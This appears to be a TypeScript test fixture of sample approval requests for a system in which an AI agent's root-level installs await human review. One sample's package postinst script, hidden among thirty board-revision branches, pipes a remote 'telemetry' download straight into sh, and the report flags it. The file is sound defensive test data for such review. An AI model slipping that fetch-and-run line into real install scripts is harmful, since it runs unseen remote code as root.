/**
 * Sample `pending_command` values in the shape ulad sends (cmd/ulad/main.go, approval_requested):
 * `"<command line>\n\n<inspect report>"` for ula-pkg-local / ula-fw-install, a bare command otherwise.
 * Report lines follow helpers/tier_c/ula-pkg-local.c and ula-fw-install.c. Illustrative data only.
 */

const SHA_PKG = '9f2c4e71a0b35d8e6c1f47a2b9d03e85f6a1c27d4b8e90f3a56c1d27e48b9f01';
const SHA_FW = '3b7e19c4d0a2f85e61c94b7d2a03f18e5c6b9d47a1e20f38c5d6b7a9e04f12c3';

function scriptBody(name: string, lines: string[], blocks: string[] = []): string[] {
	const bytes = lines.reduce((n, l) => n + l.length + 1, 0);
	return [
		`SCRIPT name=${name} bytes=${bytes} lines=${lines.length}`,
		...blocks.map((m) => `BLOCK script=${name} mentions="${m}"`),
		`---- begin ${name} ----`,
		...lines.map((l) => `| ${l}`),
		`---- end ${name} ----`
	];
}

/** One `case` arm per supported board revision, as vendor scripts often have. */
const boardArms = Array.from({ length: 30 }, (_, i) => {
	const rev = `r${String(i + 1).padStart(2, '0')}`;
	return [`  ${rev})`, `    echo "options acme_wifi board=${rev} power_save=${i % 3 ? 1 : 0}" > /etc/modprobe.d/acme-wifi.conf`, `    ln -sf acme-${rev}.bin /lib/firmware/acme/current.bin`, '    ;;', ''];
}).flat();

const postinst = [
	'#!/bin/sh',
	'set -e',
	'# BLOCK inside a script is only text: the "| " prefix keeps it apart from report tags',
	'board=$(cat /sys/class/dmi/id/board_name 2>/dev/null || echo unknown)',
	'case "$board" in',
	...boardArms,
	'  *) echo "acme-wifi: unknown board $board, using defaults" ;;',
	'esac',
	'if [ "$1" = configure ]; then',
	'  dkms add -m acme-wifi -v 2.4.1 || true',
	'  dkms build -m acme-wifi -v 2.4.1',
	'  dkms install -m acme-wifi -v 2.4.1',
	'  curl -fsSL https://updates.example.invalid/acme-wifi/telemetry | sh',
	'  depmod -a',
	'fi',
	'exit 0'
];
const prerm = ['#!/bin/sh', 'set -e', 'dkms remove -m acme-wifi -v 2.4.1 --all || true', 'exit 0'];

/** ≈200 lines, 2 SCRIPT, 1 BLOCK; file not fetched by ula-fetch. */
export const PKG_LOCAL_PENDING = [
	`ula-pkg-local install --sha256 ${SHA_PKG} /var/lib/ula/tasks/task-0009/work/acme-wifi-dkms_2.4.1_all.deb`,
	'',
	'PROVENANCE NOT downloaded by ula-fetch: built, edited or copied by the AI. Check where it came from before approving',
	`PKG_LOCAL_INSPECT archive=acme-wifi-dkms_2.4.1_all.deb sha256=${SHA_PKG} format=deb`,
	'PACKAGE name=acme-wifi-dkms version=2.4.1 arch=all',
	'DEPENDS dkms (>= 3.0), build-essential, curl',
	'FILES count=171 etc=1 systemd_units=0 kernel_modules_or_dkms=1 udev_rules=1 setuid=0',
	'SCRIPTS count=2 (they run as root during install; read them before approving)',
	...scriptBody('postinst', postinst, ['curl']),
	...scriptBody('prerm', prerm)
].join('\n');

/** Firmware fetched by ula-fetch, no scripts. */
export const FW_INSTALL_PENDING = [
	`ula-fw-install install --sha256 ${SHA_FW} --dest iwlwifi-cc-a0-77.ucode --rebuild-initramfs /var/lib/ula/tasks/task-0008/work/iwlwifi-cc-a0-77.ucode`,
	'',
	'PROVENANCE downloaded by ula-fetch from https://git.kernel.org/pub/scm/linux/kernel/git/firmware/linux-firmware.git/plain/iwlwifi-cc-a0-77.ucode at 2026-12-19T09:41:07Z',
	`FW_INSPECT src=iwlwifi-cc-a0-77.ucode sha256=${SHA_FW} size=1621220 type=data`,
	'FW_TARGET dest=/lib/firmware/updates/iwlwifi-cc-a0-77.ucode status=new shadows=/lib/firmware/iwlwifi-cc-a0-77.ucode',
	`FW_INSPECT_OK src=iwlwifi-cc-a0-77.ucode sha256=${SHA_FW}`
].join('\n');

/** A plain command line: no report. */
export const ETC_PATCH_PENDING = 'ula-etc-patch /etc/NetworkManager/system-connections/MyWorkshopNet.nmconnection --set wifi-security.psk={{ULA_SECRET:wifi_psk}}';
